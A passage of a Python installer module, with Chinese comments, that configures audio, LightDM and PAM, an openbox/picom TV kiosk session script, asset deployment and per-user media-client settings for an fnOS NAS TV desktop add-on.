        "    done\n"
        "  }\n"
        "  fix_mixer\n"
        "  # 必须再来一轮：pulseaudio 初始化完成时会把 Speaker/Headphone 重新归零，\n"
        "  # 第一次修正会被它覆盖掉。实测修正后 8 秒不被改回，说明是时序而非冲突，\n"
        "  # 等它稳定后补一轮即可。\n"
        "  sleep 6\n"
        "  fix_mixer\n"
        "fi\n"
        "exit 0\n")
    atomic_write(AUDIO_HELPER, helper, mode=0o755)
    if not user:
        return True
    home = user_home(user)
    if not home or not os.path.isdir(home):
        return True
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return True
    autostart_dir = os.path.join(home, ".config", "autostart")
    entry = os.path.join(autostart_dir, "fnos-desktop-audio.desktop")
    # 审计 2026-12-09（F-07 第 4 项）：这里原来是 makedirs + chown(目录)，
    # ~/.config/autostart 若是链接，root 会把链接目标交出去。改走 safe_paths，
    # 只修真实目录，不跟链接。
    try:
        safe_paths.ensure_dir(autostart_dir, mode=0o755, uid=uid,
                              fix_existing=True, log=log)
    except (safe_paths.UnsafePath, OSError) as exc:
        log("autostart 目录不可用，跳过自启项：%s" % exc)
        autostart_dir = ""
    if autostart_dir and not os.path.exists(entry):
        try:
            safe_paths.write_file(
                entry,
                "[Desktop Entry]\nType=Application\nName=FNOS Desktop Audio\n"
                "Exec=%s\nNoDisplay=true\nX-GNOME-Autostart-enabled=true\n" % AUDIO_HELPER,
                mode=0o644, uid=uid, log=log)
        except (safe_paths.UnsafePath, OSError) as exc:
            log("写音频自启项失败：%s" % exc)
    unit_dir = os.path.join(home, ".config", "systemd", "user")
    for unit, target in (("pulseaudio.service", "default.target.wants"),
                        ("pulseaudio.socket", "sockets.target.wants")):
        src = "/usr/lib/systemd/user/%s" % unit
        dst_dir = os.path.join(unit_dir, target)
        dst = os.path.join(dst_dir, unit)
        if os.path.exists(src) and not os.path.exists(dst):
            os.makedirs(dst_dir, exist_ok=True)
            os.symlink(src, dst)
            try:
                os.lchown(dst, uid, uid)
            except OSError:
                pass
    log("声音配置完成。")
    return True


def audio_ready():
    """声音组件是否真的就绪，而不是「dpkg 里有个包名」。

    只看 pkg_installed("pulseaudio") 会漏掉解包后未配置的状态（iU）：dpkg 认为
    装过了，配置文件 /etc/pulse/default.pa 却根本没生成，pulseaudio 启动时
    「守护进程未加载任何负载模块，拒绝工作」，面板却一直绿着「PulseAudio 已就绪」。
    真机 2026-12-06 无声事故就是被这一行绿字盖住的，必须一起校验配置产物。
    """
    if not pkg_installed("pulseaudio"):
        return False
    if pkg_unconfigured("pulseaudio"):
        return False
    return os.path.exists("/etc/pulse/default.pa")


def audio_state(user):
    """音频实况：服务在不在、有没有输出设备、用户能不能碰声卡。

    「装了 pavucontrol」不等于「有声音」——实测 fnOS 上 pulseaudio.socket
    是 enabled 却 inactive，pactl 直接 Connection refused，桌面里一点声音
    都没有。面板必须如实报出「声音服务器没跑」，而不是只显示一个音量图标。

    这里踩过一个坑：早期版本只按「输出行数」统计，于是 pactl 连不上时返回的
        Connection failure: Connection refused
        pa_context_connect() failed: Connection refused
    这两行错误信息被当成两个「输出设备」，面板反而报「声音正常，共 2 个输出
    设备」——正是最不该出现的那种虚假安全感。必须先看退出码，再校验字段结构。
    """
    out = {"running": False, "sinks": [], "in_audio_group": False,
           "cards": 0, "note": ""}
    if not user:
        out["note"] = "未指定登录用户"
        return out
    try:
        out["in_audio_group"] = "audio" in _group_members_cached().get(user, ())
    except Exception:
        pass
    try:
        uid = pwd.getpwnam(user).pw_uid
    except KeyError:
        return out
    # pactl 走 runuser 较慢且可能挂起（pulse socket 状态不稳时），而本函数
    # 每 2 秒被状态轮询调用。先用廉价 pgrep 判断 pulseaudio 是否在跑，
    # 没跑就跳过 pactl，直接返回“声音服务未运行”。
    try:
        uid0 = pwd.getpwnam(user).pw_uid
        rc0, _p = run(["pgrep", "-u", str(uid0), "-x", "pulseaudio"], timeout=3)
        if rc0 != 0:
            out["running"] = False
            out["note"] = "声音服务未运行，桌面里不会有声音"
            return out
    except Exception:
        pass
    env = ["runuser", "-u", user, "--", "env",
           "XDG_RUNTIME_DIR=/run/user/%d" % uid, "HOME=%s" % (user_home(user) or "/")]
    rc, raw = run(env + ["pactl", "list", "short", "sinks"], timeout=4)
    if rc == 0:
        # `pactl list short sinks` 每行形如： 0 <名字> <模块> <格式> <状态>
        for line in raw.splitlines():
            f = line.split()
            if len(f) >= 2 and f[0].isdigit():
                out["sinks"].append(f[1])
    rc2, cards = run(env + ["pactl", "list", "short", "cards"], timeout=4)
    if rc2 == 0:
        out["cards"] = len([ln for ln in cards.splitlines()
                            if len(ln.split()) >= 2 and ln.split()[0].isdigit()])
    rc3, proc = run(["pgrep", "-u", str(uid), "-x", "pulseaudio"], timeout=10)
    out["running"] = rc3 == 0 and bool(proc.strip())
    if out["sinks"]:
        out["note"] = "声音正常，共 %d 个输出设备（默认 %s）" % (
            len(out["sinks"]), out["sinks"][0])
    elif not out["running"]:
        out["note"] = "声音服务未运行，桌面里不会有声音"
    elif out["cards"]:
        out["note"] = "声音服务在运行、声卡已识别，但没有任何输出设备（检查接线）"
    else:
        out["note"] = "声音服务在运行，但没识别到声卡"
    if not out["in_audio_group"]:
        out["note"] += "；用户不在 audio 组，非图形会话下可能无权访问声卡"
    return out


def ensure_audio_group(user):
    """把用户加入 audio 组，否则拿不到声卡。

    实测（192.168.1.11）：/dev/snd/controlC0 等设备是 crw-rw----+ root audio，
    ACL 里没有任何普通用户条目，而 tvuser 只在 Users/Administrators 组里，
    直接打开声卡得到 Permission denied。ALSA 以 root 播放却是正常的
    （Time per period = 2.686486），说明声卡硬件没问题，纯粹是组权限。

    图形登录时 logind 会按 seat 给用户补 ACL，所以「登录桌面后有声音、
    SSH 里 pactl 却连不上」这种分裂现象很常见。加入 audio 组是一劳永逸的做法。
    加组要重新登录才生效，安装阶段先补上，并如实告知。
    """
    if not user:
        return True
    try:
        pw = pwd.getpwnam(user)
    except KeyError:
        return True
    if not grp.getgrnam("audio"):
        log("系统没有 audio 组，跳过加组。")
        return True
    if "audio" in [g.gr_name for g in grp.getgrall() if user in g.gr_mem]:
        return True
    try:
        run(["usermod", "-a", "-G", "audio", user], timeout=60)
        log("已将 %s 加入 audio 组（需重新登录后完全生效）。" % user)
    except Exception as exc:  # usermod 在个别环境不可用
        log("将 %s 加入 audio 组失败：%s" % (user, exc))
    return True


def lan_ip():
    """取本机局域网地址，用来拼「浏览器打开这个网址」的提示。"""
    rc, out = run(["ip", "-4", "route", "get", "1.1.1.1"], timeout=5)
    if rc == 0 and " src " in out:
        return out.split(" src ", 1)[1].split()[0]
    rc, out = run(["hostname", "-I"], timeout=5)
    for ip in out.split():
        if ip.startswith(("192.168.", "10.", "172.")) and not ip.startswith("172.17."):
            return ip
    return ""


def ensure_lightdm_override():
    """修正 Debian lightdm 的 Restart=always。

    实测坑：Debian 的 lightdm.service 带 Restart=always，一旦 systemd 因
    final-sigterm 超时强杀 unit，lightdm 会立刻自己再拉起来，于是永远停不掉；
    同时反复拉起会重复触发 Xorg 的 console_lock 自死锁。
    这里下发 drop-in 关闭 Restart，并收紧停止超时与杀进程方式。
    """
    body = ("# 由 fnos-desktop 生成\n"
            "[Service]\n"
            "Restart=no\n"
            "TimeoutStopSec=20\n"
            "KillMode=mixed\n")
    try:
        if os.path.exists(LIGHTDM_OVERRIDE):
            with open(LIGHTDM_OVERRIDE, encoding="utf-8") as fh:
                if fh.read() == body:
                    return True
        atomic_write(LIGHTDM_OVERRIDE, body)
        systemctl("daemon-reload", timeout=60)
        systemctl("reset-failed", "lightdm", timeout=30)
        log("已写入 LightDM systemd drop-in（关闭 Restart=always）。")
    except OSError as exc:
        log("写入 LightDM drop-in 失败：%s" % exc)
        return False
    return True


def ensure_user_linger(user):
    """为桌面登录用户开启 systemd linger。

    没有 linger 时，用户的 systemd user 实例在图形会话之外随时可能被回收，
    /run/user/<uid>/bus 上没有任何服务（实测连 org.freedesktop.systemd1 都没有），
    xfce4-session 通过 D-Bus 调用 systemd 时拿到空代理，报
        g_dbus_proxy_call_sync_internal: assertion 'G_IS_DBUS_PROXY (proxy)' failed
    进而无法启动桌面组件。
    """
    if not user:
        return True
    rc, out = run(["loginctl", "show-user", user, "--property=Linger"],
                  timeout=20)
    if rc == 0 and "Linger=yes" in out:
        return True
    log("为用户 %s 开启 systemd linger（保证 D-Bus 会话总线可用）" % user)
    rc, out = run(["loginctl", "enable-linger", user], timeout=30)
    if rc != 0:
        log("开启 linger 失败：%s" % out.strip()[:200])
        return True  # 不阻断安装，诊断面板会显示
    return True


def ensure_pam_systemd():
    """确保 lightdm 的 PAM 会话加载 pam_systemd。

    没有 pam_systemd，lightdm 登录时不会为用户建立 systemd user 会话，
    因而不会创建 XDG_RUNTIME_DIR 与其中的 D-Bus 会话总线 socket。
    /etc/X11/Xsession.d/20dbus_xdg-runtime 依赖
    $XDG_RUNTIME_DIR/bus 存在才导出 DBUS_SESSION_BUS_ADDRESS；
    该变量缺失时 xfce4-session 连不上 D-Bus，xfconfd 起不来，
    登录报「未能载入安全会话 / 未能确定安全会话名称」。

    幂等：只在缺失时补一行，且不改动该文件里的其它规则。
    """
    path = "/etc/pam.d/lightdm"
    try:
        with open(path, encoding="utf-8") as fh:
            lines = fh.read().splitlines()
    except OSError:
        return False
    if any(re.match(r"\s*session\s+.*pam_systemd\.so", ln) for ln in lines
           if not ln.strip().startswith("#")):
        return True
    # 插到第一个 @include common-session 之前，保证它在本会话生效
    insert_at = len(lines)
    for idx, ln in enumerate(lines):
        s = ln.strip()
        if s.startswith("@include common-session") or s.startswith("session ") \
                and "pam_loginuid" in s:
            insert_at = idx
            break
    lines.insert(insert_at, "session    optional   pam_systemd.so")
    atomic_write(path, "\n".join(lines) + "\n", mode=0o644)
    log("已在 %s 补充 pam_systemd（图形会话需要 D-Bus 会话总线）" % path)
    return True


# ------------------------------------------------------------ fnos TV 电视桌面

# 会话入口。Name 显示在 lightdm 登录界面的会话列表里；Exec 用 openbox-session
# 做会话底座——openbox 读 XDG autostart 并管理全屏窗口，真正的界面由
# /usr/local/bin/fnos-tv-launcher（本应用自 ship）画出。
TV_XSESSIONS_BODY = """[Desktop Entry]
Name=fnos TV
Comment=飞牛电视桌面：遥控器操作的影视/相册/音乐大屏界面
Exec=fnos-tv-session
TryExec=fnos-tv-session
Type=Application
DesktopNames=fnos-tv
Keywords=tv;media;kiosk;
Icon=video-display
"""

# 会话包装脚本。为什么不能直接 Exec=fnos-tv-launcher：
# lightdm 会话里没有窗口管理器时全屏窗口虽可显示，但失去焦点管理、
# 多屏/分辨率变化没人兜底；也不能 Exec=openbox-session——openbox 只会跑
# XDG autostart，启动器不在其中（真机实测：登录后只有 openbox 没有 UI）。
# 所以由本脚本把两者串起来：后台起启动器，exec openbox 管窗口。
TV_SESSION_BODY = '#!/bin/sh\n# 由 fnos-desktop 生成：fnos TV 会话入口\n#\n# 后端（直播 8765 / 相册 8766 / 光鸭反代 8767）改为**按需启动**：\n# 启动器在打开对应应用前拉起、首页空闲 5 分钟自动回收。\n# 常驻三个 Python 进程要 ~70MB 内存，而绝大多数时间电视只停在首页。\n#\n# 应用中心升级后 /usr/local/bin/fnos-tv-album 可能还是旧副本（实测出现过\n# album_client.py 缺 has_session，导致相册页「无法读取相册 / 服务未就绪」），\n# 启动前和后端目录对齐一次，避免手工/半升级造成的版本漂移。\n# 电视桌面不启用输入法（启动器里摘掉 IM 环境变量）\nALBUM_SRC=/usr/local/apps/@appcenter/fnos-desktop/server\nALBUM_DST=/usr/local/bin/fnos-tv-album\nif [ -d "$ALBUM_SRC" ] && [ -d "$ALBUM_DST" ]; then\n    for f in album_client.py cdp_cookies.py fnos_login.py tls_pin.py tvuser.py; do\n        [ -f "$ALBUM_SRC/$f" ] || continue\n        cmp -s "$ALBUM_SRC/$f" "$ALBUM_DST/$f" || cp -f "$ALBUM_SRC/$f" "$ALBUM_DST/$f"\n    done\nfi\n# 会话服务组：遥控代理（fntv-remote）、本地后端（fntv-side@）、语音\n# （fntv-voice@）都是 systemd 用户单元，不再由这个脚本 pkill / while 循环\n# 各管一套。脚本只负责两件事：会话开始时 start，会话结束时 stop。\n#\n# 为什么要显式 stop：这台机器 logind 开了 Linger（loginctl show-user 显示\n# Linger=yes），注销后 user manager 和它的单元照样活着；不 stop 就会留下\n# 一整组服务占着端口和内存，下一个会话直接撞端口。\nXDG_RUNTIME_DIR="${XDG_RUNTIME_DIR:-/run/user/$(id -u)}"\nexport XDG_RUNTIME_DIR\nsystemctl --user stop fntv-session.target 2>/dev/null\n# 旧版本（<2.7.83）的后端/遥控代理是会话脚本 Popen、while 循环拉起来的，\n# 不归 systemd 管。单元刚停干净，此刻还活着的只能是旧代码留下的孤儿，\n# 清一次免得撞端口；新版本里这几条永远打不到东西（进程都在单元的 cgroup\n# 里，已随上一条一起停掉）。\npkill -f \'fnos-tv-live/server.py\' 2>/dev/null\npkill -f \'fnos-tv-album/server.py\' 2>/dev/null\npkill -f \'fnos-tv-guangya/server.py\' 2>/dev/null\npkill -f \'fnos-tv-files/server.py\' 2>/dev/null\npkill -f \'tv_remote_agent.py\' 2>/dev/null\n# 单元文件装在 /etc/systemd/user（随包安装），用户管理器要重扫一次才认得\n# 新版本；第一次会话尤其需要。\nsystemctl --user daemon-reload 2>/dev/null\nsystemctl --user import-environment DISPLAY XAUTHORITY LANG LC_ALL 2>/dev/null\nif systemctl --user start fntv-session.target 2>/dev/null; then\n    echo "[fnos-tv-session] 会话服务组已启动（fntv-session.target）"\nelse\n    echo "[fnos-tv-session] 会话服务组启动失败：单元没装？语音/遥控/本地后端将不可用"\nfi\nstop_group() {\n    systemctl --user stop fntv-session.target 2>/dev/null\n}\n# EXIT / TERM / INT 都要收：面板「停止桌面」发的是 TERM，正常退出走 EXIT。\n# 不靠「会话结束自动清理」——Linger=yes 的机器上那条路根本不存在。\ntrap \'stop_group\' EXIT\ntrap \'stop_group; exit 0\' TERM INT HUP\n# 合成器：语音浮层的真透明（ARGB）只有存在合成器时才成立。没有合成器时\n# X 会直接忽略 alpha，浮层就是一块死黑，所以启动器发现没合成器会自动退回\n# 「抓屏磨砂」模式 —— 那条路不需要合成器，但边缘和实时性都差一档。\n# picom 优先（带 kernel/gaussian 真模糊，浮层是块磨砂玻璃），xcompmgr 只当\n# 退路（更轻，但只能硬透明）。两个都没装也不影响桌面启动。\nif command -v picom >/dev/null 2>&1; then\n    if ! pgrep -x picom >/dev/null 2>&1; then\n        # 临时文件不能写死 /tmp：以前是 /tmp/fnos-tv-picom.conf，某次用 root 跑会话\n        # 留下 644 的 root 文件，之后桌面用户每个会话都写不进去 —— picom 一次都没\n        # 起来过（日志里三条 Permission denied），没有合成器，半透明浮层只能退回\n        # 抓屏、脏帧更容易留在屏上。改放 $XDG_RUNTIME_DIR（每用户 0700，logout 自清）。\n        PICOM_DIR=\"${XDG_RUNTIME_DIR:-/tmp}/fnos-tv\"\n        mkdir -p \"$PICOM_DIR\" 2>/dev/null || PICOM_DIR=/tmp\n        PICOM_CONF=\"$PICOM_DIR/picom.conf\"\n        PICOM_LOG=\"$PICOM_DIR/picom.log\"\n        rm -f \"$PICOM_CONF\" \"$PICOM_LOG\" 2>/dev/null\n        cat > \"$PICOM_CONF\" <<\'PICOM\'\n# xrender 是 CPU 合成：4K 一帧要搬整屏，桌面每秒重绘 15 次（宠物走动）时\n# 实测 GPU 有 21~27% 的采样卡在 100%、启动器吃 9~12% 单核；glx 同一场景\n# 只有 6.8% / 4.6%。老机器起不来 glx 会自动退 xrender（见下）。\nvsync = true;\n# 全屏 kiosk 窗口本来就没什么可合成的：不加这一句，宠物每走一帧 picom 都要\n# 重做一遍整屏 4K，实测 24fps 走动时 GPU 均值 35%；加上之后同一场景 11.6%。\n# 有 ARGB 浮层（语音/音量）时它会自动回到合成状态，浮层的真透明不受影响。\nunredir-if-possible = true;\nuse-damage = true;\nblur-background = true;\nblur-method = "kernel";\nblur-kernel = "gaussian";\nblur-radius = 10;\nblur-strength = 1;\nshadow = false;\nfading = false;\nPICOM\n        setsid picom --config \"$PICOM_CONF\" --backend glx >>\"$PICOM_LOG\" 2>&1 &\n        sleep 0.8\n        # glx 起不来（没 EGL 的老机器）退一档 xrender，再不行交给下面的 xcompmgr。\n        if ! pgrep -x picom >/dev/null 2>&1; then\n            setsid picom --config \"$PICOM_CONF\" --backend xrender >>\"$PICOM_LOG\" 2>&1 &\n            sleep 0.6\n        fi\n    fi\nelif command -v xcompmgr >/dev/null 2>&1; then\n    pgrep -x xcompmgr >/dev/null 2>&1 || setsid xcompmgr -n -C >/dev/null 2>&1 &\nfi\n\n#\n# 启动器看门狗：自绘 kiosk 一旦异常退出就是整屏黑，遥控器怎么按都没反应，\n# 用户只能拔电源。所以这里用 restart 循环 + 3 秒退避兜底，并把退出码写进\n# 会话日志（~/.xsession-errors / journalctl）方便事后定位。\n(\n    while :; do\n        /usr/local/bin/fnos-tv-launcher\n        code=$?\n        # 不能用「退出码 >=128 就不重启」判断：真机验证时 kill -9 得到的是\n        # 137，同样属于异常退出，必须重启。唯一该停的情况是 X 会话已经没了\n        # （关机/注销），此时 xset 连不上，直接退出即可。\n        if ! xset q >/dev/null 2>&1; then\n            echo "[fnos-tv-session] X 已不可用，停止重启（code=$code）"\n            exit 0\n        fi\n        echo "[fnos-tv-session] launcher 退出（code=$code），3 秒后重启"\n        sleep 3\n    done\n) &\n# 窗口管理器配置：kiosk 窗口要作为「普通窗口 + 无边框」存在。\n# 不能用 Qt 的 FramelessWindowHint（xcb 会标成\n# _KDE_NET_WM_WINDOW_TYPE_OVERRIDE，openbox 当作不受管理的置顶\n# 窗口，mpv 的 --ontop 叠层会被压在下面）；也不能用 fullscreen\n# （全屏窗口在最高层）。改用 openbox 应用规则去边框。\nRC=/usr/local/bin/fnos-tv-openbox-rc.xml\n# 不能 exec：exec 把 shell 换掉之后 trap 就永远不会跑，fntv-session.target\n# 会跨会话活下去（Linger=yes）。这里前台跑 openbox，回来再收尾。\nif [ -f "$RC" ]; then\n    openbox --config-file "$RC"\nelse\n    openbox-session\nfi\ncode=$?\necho "[fnos-tv-session] openbox 退出（code=$code），结束会话"\n# 启动器看门狗在后台子 shell 里，openbox 走了它不会自己退：先收它，\n# 再由 stop_group / EXIT trap 收掉整组服务。\npkill -f \'/usr/local/bin/fnos-tv-launcher\' 2>/dev/null\nstop_group\nexit 0\n'

def ensure_tv_assets():
    """把随包发布的 TV 素材（背景图 / 入口图标）部署到 /usr/local/share。

    这些文件不来自任何已安装应用，必须由本应用自带：新机器上没部署时，
    电视桌面是纯黑背景 + 首字色块（实测 测试机）。
    """
    src = os.path.join(APPDEST, "server", "tv-assets")
    if not os.path.isdir(src):
        log("TV 素材源缺失：%s" % src)
        return True
    os.makedirs(TV_ASSETS_DIR, exist_ok=True)
    try:
        os.chmod("/usr/local/share/fnos-tv", 0o755)
        os.chmod(TV_ASSETS_DIR, 0o755)
    except OSError:
        pass
    copied = 0
    for name in sorted(os.listdir(src)):
        sp = os.path.join(src, name)
        if not os.path.isfile(sp):
            continue
        dp = os.path.join(TV_ASSETS_DIR, name)
        try:
            # 按内容比对，不能只看大小：换图标时新旧图都是 198x198、字节数可能一模一样，
            # 只看 size 会让「素材已更新」永远部署不上去（电视上一直是旧图）。
            if (not os.path.exists(dp)
                    or not filecmp.cmp(sp, dp, shallow=False)):
                shutil.copyfile(sp, dp)
                copied += 1
            os.chmod(dp, 0o644)
        except OSError as exc:
            log("TV 素材拷贝失败 %s：%r" % (name, exc))
    log("TV 素材已部署：%s（本次更新 %d 个文件）" % (TV_ASSETS_DIR, copied))
    return True


def sync_icons_now():
    """升级后立即补齐应用图标。

    升级会删掉包文件目录，生成出来的 app_*.png 一起没了；以前要等有人打开面板
    （GET /api/tv-apps 才补），电视上就一直是首字方块（真机反复踩）。
    这里在 ensure_tv_session（root、装完/升级完就跑）阶段补一次。
    """
    try:
        with open(TV_APPS_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return 0
    apps = data.get("apps")
    home = data.get("home")
    if not isinstance(apps, list):
        return 0
    fixed = backfill_app_icons(apps)
    if fixed:
        data["apps"] = apps
        if not isinstance(home, list):
            home = []
        try:
            atomic_write(TV_APPS_CONF,
                         json.dumps(data, ensure_ascii=False, indent=2),
                         mode=0o644)
            sync_tv_conf_mirror()
            log("升级后补齐 %d 个应用图标" % fixed)
        except OSError as exc:
            log("补齐图标写回失败：%r" % (exc,))
    return fixed


TV_VOLUME_MODULE = "/usr/local/bin/tv_volume.py"


def ensure_tv_volume():
    """部署音量模块到 /usr/local/bin，升级不丢。

    启动器、原生直播、原生播放器都从这里 import。**必须和宿主程序同目录**：
    它们运行时的 sys.path 首项就是自己所在目录，拷到别处等于没拷。

    这个文件缺失时不会崩（各处都是软导入 + 回退），但「会话级抓键」和
    「音量只有一个实现」这两条会静默失效 —— 也就是 1.9.68 之前那个反复
    复发的坑。所以部署失败要留日志，别当成无所谓。
    """
    src = os.path.join(APPDEST, "server", "tv_volume.py")
    if not os.path.isfile(src):
        log("音量模块源缺失：%s（音量键退回各进程自行处理）" % src)
        return False
    try:
        shutil.copyfile(src, TV_VOLUME_MODULE)
        os.chmod(TV_VOLUME_MODULE, 0o644)
        return True
    except OSError as exc:
        log("音量模块部署失败：%r" % (exc,))
        return False


def ensure_live_native():
    """部署原生直播（独立窗口）到 /usr/local/bin，升级不丢。"""
    src = os.path.join(APPDEST, "server", "live_native.py")
    dst = "/usr/local/bin/fnos-tv-live-native.py"
    if not os.path.isfile(src):
        log("原生直播源缺失：%s" % src)
        return False
    try:
        shutil.copyfile(src, dst)
        os.chmod(dst, 0o755)
        # live_native.py 里 `import tv_volume` 依赖同目录，必须一起拷
        ensure_tv_volume()
        atomic_write(LIVE_NATIVE_RUN, LIVE_NATIVE_RUN_BODY, mode=0o755)
        return True
    except OSError as exc:
        log("原生直播部署失败：%r" % (exc,))
        return False


def fnos_web_gateway_base():
    """fnOS Web 网关的本地地址（影视TV 必须走它，不能走 trim.media 的 8005）。

    为什么：8005 是 trim.media 自己的端口，只列出「本机注册的本地媒体库」；
    经过 nginx 网关（默认 5666）才带上影视在线扩展注册的在线库。
    laomi 实测（同一账号、同一台机器）：
        8005  -> mediadb_list 返回 1 个库（「123」，共 2 条）
        5666  -> 返回 9 个库（「123」+ 热门电影/热门剧集/动漫新番/热门综艺/海量… 共 17182 条）
    所以电视上看到的「内容多少」取决于入口，不是账号。
    """
    port = 5666
    try:
        with open("/usr/trim/etc/network_gateway_setting.conf", encoding="utf-8") as fh:
            cfg = json.load(fh)
        port = int(((cfg.get("schema") or {}).get("http") or {}).get("port") or 5666)
    except (OSError, ValueError, TypeError):
        pass
    return "http://127.0.0.1:%d" % port


def _is_legacy_media_port(url):
    """是不是旧注入的「本机 8005 直连」地址（trim.media 自身端口）。"""
    text = (url or "").strip()
    if "://" not in text:          # 用户手输可能不带协议
        text = "http://" + text
    try:
        p = urlparse(text)
    except ValueError:
        return False
    host = (p.hostname or "").lower()
    return host in ("127.0.0.1", "localhost", "::1") and (p.port == 8005)


def _write_media_tv_user_config():
    """给桌面用户写影视TV 的每机配置（0600、属主为本人）。

    审计 2026-11-24：默认配置里不允许再带任何凭据/服务器地址。
    影视TV 运行在本机，影视后端（trim.media）默认监听 127.0.0.1:8005，
    所以这里按「本机地址 + 面板已保存的 NAS 账号」生成用户级配置：
      - 已有配置里的非空字段一律保留（用户在影视TV 里改过服务器不会被覆盖）；
      - 只有缺失/空值才补；
      - 文件放 ~/.config/fn-media-tv/config.json，0700 目录 + 0600 文件。
    """
    conf = read_conf()
    user = conf.get("user") or detect_user()
    home = user_home(user)
    if not home or not os.path.isdir(home):
        log("影视TV 用户配置跳过：找不到桌面用户 %r 的家目录" % user)
        return False
    path = os.path.join(home, ".config", "fn-media-tv", "config.json")
    data = {}
    try:
        with open(path, encoding="utf-8") as fh:
            loaded = json.load(fh)
        if isinstance(loaded, dict):
            data = loaded
    except (OSError, ValueError):
        data = {}
    gw = fnos_web_gateway_base()
    cur_server = str(data.get("server") or "").strip()
    if not cur_server:
        data["server"] = gw
    elif _is_legacy_media_port(cur_server):
        # 1.11.130 前注入的是 127.0.0.1:8005，只能看到本地库（真机上是 1 个库 2 条），
        # 在线扩展的在线库一个都不出现，表现为「同一个账号换台机器内容就少一大截」。
        log("影视TV 服务器地址从旧的 8005 直连改为 fnOS 网关：%s -> %s"
            % (cur_server, gw))
        data["server"] = gw
    if not str(data.get("username") or "").strip():
        data["username"] = conf.get("nas_user", "")
    if not str(data.get("password") or "").strip():
        data["password"] = conf.get("nas_pass", "")
    data.setdefault("device_name", "fnos-tv-native")
    data.setdefault("quality", "auto")
    data.setdefault("subtitle_language", "zh-CN")
    data.setdefault("audio_language", "zh-CN")
    try:
        # 审计 2026-12-09（F-07）：父目录 ~/.config/fn-media-tv 以前是
        # makedirs + 直接 chown/chmod，链接会被跟随。改走 safe_paths。
        pw = pwd.getpwnam(user)
        body = json.dumps(data, ensure_ascii=False, indent=2)
        safe_paths.write_file(path, body, mode=0o600,
                              uid=pw.pw_uid, gid=pw.pw_gid, dir_mode=0o700,
                              log=log)
        log("影视TV 用户配置已写入：%s（server=%s）"
            % (path, data.get("server") or "未设置"))
        return True
    except safe_paths.UnsafePath as exc:
        log("影视TV 用户配置目录不安全，已拒绝写入：%s" % exc)
        return False
    except (OSError, KeyError) as exc:
        log("影视TV 用户配置写入失败：%r" % (exc,))
        return False


def ensure_media_tv():
    """部署「影视TV」原生客户端到 /usr/local/bin，升级不丢。

    和直播 / 相册同一个理由：桌面用户读不到 /var/apps 下的包目录，所以整份
    拷到 /usr/local/bin。升级时 fnOS 会先删再建 target 目录，拷出来之后
    正在跑的会话不受影响。

    源缺失只降级这一个入口，不影响 TV 桌面其余功能，所以这里不抛异常。
    """
    src_dir = os.path.join(APPDEST, "native", "media-tv")
    if not os.path.isdir(src_dir):
        log("影视TV 源缺失：%s（该入口将不可用）" % src_dir)
        return False
    try:
        if os.path.isdir(MEDIA_TV_DIR):
            shutil.rmtree(MEDIA_TV_DIR)
        shutil.copytree(src_dir, MEDIA_TV_DIR,
                        ignore=shutil.ignore_patterns("__pycache__", "*.pyc"))
        for root, _dirs, files in os.walk(MEDIA_TV_DIR):
            os.chmod(root, 0o755)
            for f in files:
                os.chmod(os.path.join(root, f), 0o644)
        atomic_write(MEDIA_TV_RUN, MEDIA_TV_RUN_BODY, mode=0o755)
        _write_media_tv_user_config()
        log("影视TV 已部署：%s（入口 %s）" % (MEDIA_TV_DIR, MEDIA_TV_RUN))
        return True
    except OSError as exc:
        log("影视TV 部署失败：%r" % (exc,))
        return False


XORG_DISPLAY_CONF = "/etc/X11/xorg.conf.d/99-fnos-tv-display.conf"


def _pci_to_busid(pci):
    """0000:00:02.0 -> PCI:0:2:0（Xorg BusID 不带 domain）。"""
    try:
        _dom, bus, rest = pci.split(":")
        dev, func = rest.split(".")
        return "PCI:%d:%d:%d" % (int(bus, 16), int(dev, 16), int(func, 16))
    except Exception:
        return ""


def ensure_display_gpu_xorg():
    """让 Xorg 只启用「接显示器」的那张卡。

    多卡机器上 Mesa/Xorg 默认会选 boot_vga，不一定是接显示器的卡；结果是
    解码在一张、GL 渲染在另一张，每帧跨卡拷贝，CPU 比单卡还差。
    这里按 /sys/class/drm 的 connected 结果写一份单卡 Xorg 配置，重启会话后
    Xorg 只剩显示卡一个 provider，mpv/Chromium/Qt 都不会再碰另一张卡。
    这是按显示卡走的通用规则，不写死某一台机器的型号或 render 节点。
    """
    try:
        from vaapi_gpu import _gpus, display_gpu
        gpus = _gpus()
        gpu = display_gpu()
        if len(gpus) <= 1 or not gpu or not gpu.get("pci"):
            try:
                os.unlink(XORG_DISPLAY_CONF)
            except FileNotFoundError:
                pass
            return True
        busid = _pci_to_busid(gpu["pci"])
        if not busid:
            log("显示 GPU BusID 解析失败：%r" % (gpu.get("pci"),))
            return False
        body = """Section "ServerFlags"
    Option "AutoAddGPU" "false"
EndSection

Section "Device"
    Identifier "fnos-tv-display"
    Driver "modesetting"
    BusID "%s"
EndSection

Section "Screen"
    Identifier "fnos-tv-screen"
    Device "fnos-tv-display"
EndSection

Section "ServerLayout"
    Identifier "fnos-tv-layout"
    Screen 0 "fnos-tv-screen"
EndSection
""" % busid
        old = ""
        try:
            with open(XORG_DISPLAY_CONF, encoding="utf-8") as fh:
                old = fh.read()
        except FileNotFoundError:
            pass
        if old != body:
            os.makedirs(os.path.dirname(XORG_DISPLAY_CONF), exist_ok=True)
            atomic_write(XORG_DISPLAY_CONF, body, mode=0o644)
            log("Xorg 单卡配置已更新：%s（显示 GPU %s，%s）"
                % (XORG_DISPLAY_CONF, gpu.get("card"), busid))
        return True
    except Exception as exc:
        log("Xorg 单卡配置失败（不影响启动）：%r" % (exc,))
        return False


def _tv_desktop_user():
    """面板视角的桌面用户（配置里写的，没写就自动挑一个）。"""
    try:
        user = str(read_conf().get("user") or "").strip()
    except Exception:                             # noqa: BLE001 — 配置读不到也要能用
        user = ""
    return user or detect_user()


def display_xrandr(args, timeout=15):
    """以桌面用户身份跑 xrandr。

    面板是 root，DISPLAY / XAUTHORITY 都不在自己身上；而「这台显示器支持哪些
    档位」只有接到那个 X 会话上才看得到，所以必须 runuser 过去。
    """
    user = _tv_desktop_user()
    try:
        uid = pwd.getpwnam(user).pw_uid
        home = user_home(user)
    except KeyError:
        return 127, "找不到桌面用户：%r" % (user,)
    return run(["runuser", "-u", user, "--", "env",
                "DISPLAY=:0", "XAUTHORITY=%s/.Xauthority" % home,
                "XDG_RUNTIME_DIR=/run/user/%d" % uid] + list(args),
               timeout=timeout)


def native_apps_running():
